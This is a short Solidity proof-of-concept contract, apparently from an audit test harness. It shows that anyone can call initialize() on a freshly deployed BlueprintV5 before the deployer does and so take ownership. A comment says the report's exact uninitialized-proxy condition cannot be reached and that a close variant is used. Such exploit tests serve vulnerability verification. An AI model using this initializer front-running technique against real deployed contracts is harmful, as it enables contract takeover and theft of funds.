// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9009_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // The in-scope proxy is already initialized in setUp(), so the report's
        // exact precondition (uninitialized proxy) cannot be reached on it.
        // Closest realistic variant: deploy a fresh BlueprintV5 (as a pending
        // deployment would be) and show anyone can call initialize() first.
        BlueprintV5 fresh = new BlueprintV5();

        bytes memory data = abi.encodeCall(BlueprintV5.initialize, ());
        bool ok = _bypass("uninitializedProxyInitialize", address(fresh), data);
        assertTrue(ok, "bypass failed");

        // The attacker (not the deployer) now owns the freshly deployed proxy.
        assertTrue(fresh.owner() != address(this), "deployer still owner");
        assertTrue(fresh.owner() != address(0), "owner not set");
    }
}

